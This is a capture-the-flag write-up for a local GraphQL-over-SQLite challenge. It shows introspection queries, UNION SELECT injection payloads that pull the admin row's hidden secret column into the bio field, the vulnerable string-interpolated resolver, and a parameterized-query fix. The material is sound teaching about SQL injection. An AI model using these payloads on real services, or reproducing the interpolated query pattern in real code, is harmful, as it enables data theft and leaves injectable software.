# Shadow Directory Writeup

## Summary

The challenge exposes a small GraphQL API backed by SQLite. The `secret` column is not available in the GraphQL schema, but the `users(search:)` resolver builds a SQL query with direct string interpolation. By injecting a UNION SELECT payload through the GraphQL argument, we can copy the hidden `secret` column into the exposed `bio` field and read the flag.

Flag:

```text
V01D{graphql_resolver_union_injection}
```

## 1. Start the Challenge

Run the service:

```bash
docker compose up --build
```

Open:

```text
http://localhost:5000/
```

The GraphQL endpoint is:

```text
http://localhost:5000/graphql
```

## 2. Enumerate the GraphQL Schema

Send an introspection query to discover available queries:

```graphql
query {
  __type(name: "Query") {
    fields {
      name
      args {
        name
        type {
          kind
          name
          ofType {
            kind
            name
          }
        }
      }
    }
  }
}
```

The important result is:

```text
users(search: String!): [User!]!
```

Now inspect the `User` type:

```graphql
query {
  __type(name: "User") {
    fields {
      name
      type {
        kind
        name
        ofType {
          kind
          name
        }
      }
    }
  }
}
```

The public fields are:

```text
id
username
displayName
role
bio
```

There is no `secret` or `flag` field exposed directly.

## 3. Test the Normal Search Query

Send a normal query:

```graphql
query {
  users(search: "a") {
    id
    username
    displayName
    role
    bio
  }
}
```

The API returns public directory entries. This confirms that `search` is the main input to investigate.

## 4. Confirm Injection

Send a single quote inside the `search` argument:

```graphql
query {
  users(search: "'") {
    username
    bio
  }
}
```

The API returns a database error similar to:

```text
database rejected search: near ...
```

That means the GraphQL resolver is passing our argument into a SQL query unsafely.

## 5. Determine the Column Count

The public `User` type has five fields, and the backend query also returns five columns:

```text
id, username, displayName, role, bio
```

A quick UNION test can confirm this:

```graphql
query {
  users(search: "x%' UNION SELECT 1, 'u', 'd', 'r', 'b'--") {
    id
    username
    displayName
    role
    bio
  }
}
```

If the response contains the injected row, then the UNION shape is correct.

## 6. Extract the Flag

The goal is to read the hidden `secret` column from the `admin` row. Because `bio` is exposed in GraphQL, place the hidden `secret` value in the fifth selected column:

```graphql
query {
  users(search: "x%' UNION SELECT 999, username, 'flag', role, secret FROM users WHERE username='admin'--") {
    id
    username
    displayName
    role
    bio
  }
}
```

Expected response:

```json
{
  "data": {
    "users": [
      {
        "id": "999",
        "username": "admin",
        "displayName": "flag",
        "role": "admin",
        "bio": "V01D{graphql_resolver_union_injection}"
      }
    ]
  }
}
```

The flag appears in the `bio` field:

```text
V01D{graphql_resolver_union_injection}
```

## Why It Works

The vulnerable resolver creates a SQL query like this:

```python
sql = (
    "SELECT id, username, display_name AS displayName, role, bio "
    f"FROM users WHERE username LIKE '%{search}%' "
    f"OR display_name LIKE '%{search}%' ORDER BY id ASC"
)
```

Because `search` is inserted directly into the query, the payload closes the `LIKE` string, adds a `UNION SELECT`, and comments out the rest of the original SQL.

The hidden `secret` column is not part of the GraphQL schema, but SQL injection happens before GraphQL serializes the returned rows. The injected row maps `secret` into the exposed `bio` field, so GraphQL returns it normally.

## Fix

Use parameterized SQL queries instead of string interpolation:

```python
rows = db.execute(
    """
    SELECT id, username, display_name AS displayName, role, bio
    FROM users
    WHERE username LIKE ? OR display_name LIKE ?
    ORDER BY id ASC
    """,
    (f"%{search}%", f"%{search}%"),
).fetchall()
```

Also avoid returning raw database errors to clients in production.
